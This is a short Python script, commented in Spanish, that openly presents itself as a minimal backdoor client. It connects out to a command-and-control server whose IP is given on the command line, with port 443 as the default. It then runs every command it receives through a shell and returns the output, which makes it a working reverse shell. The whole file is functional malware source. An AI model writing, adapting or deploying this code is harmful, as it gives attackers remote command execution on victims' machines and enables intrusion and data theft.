#!/usr/bin/env python3
"""
Cliente backdoor minimalista:
- Se conecta al listener (C2)
- Recibe comandos, los ejecuta y retorna la salida
- Termina si recibe 'exit'
"""
import argparse
import socket
import subprocess


def parse_args():
    p = argparse.ArgumentParser(description="Minimal backdoor client")
    p.add_argument("--server", required=True, help="IP del servidor C2")
    p.add_argument("--port", type=int, default=443, help="Puerto del servidor (default: 443)")
    p.add_argument("--encoding", default="cp850", help="Encoding para salida (default: cp850 en Windows)")
    return p.parse_args()


def run_command(cmd: str, encoding: str) -> str:
    try:
        output = subprocess.check_output(cmd, shell=True)
        return output.decode(encoding, errors="ignore")
    except subprocess.CalledProcessError as e:
        return (e.output or b"").decode(encoding, errors="ignore")


def main():
    args = parse_args()

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((args.server, args.port))

    try:
        while True:
            data = sock.recv(4096)
            if not data:
                break
            cmd = data.decode(errors="ignore").strip()
            if cmd.lower() == "exit":
                break
            result = run_command(cmd, args.encoding)
            sock.sendall(result.encode(errors="ignore"))
    finally:
        sock.close()


if __name__ == "__main__":
    main()
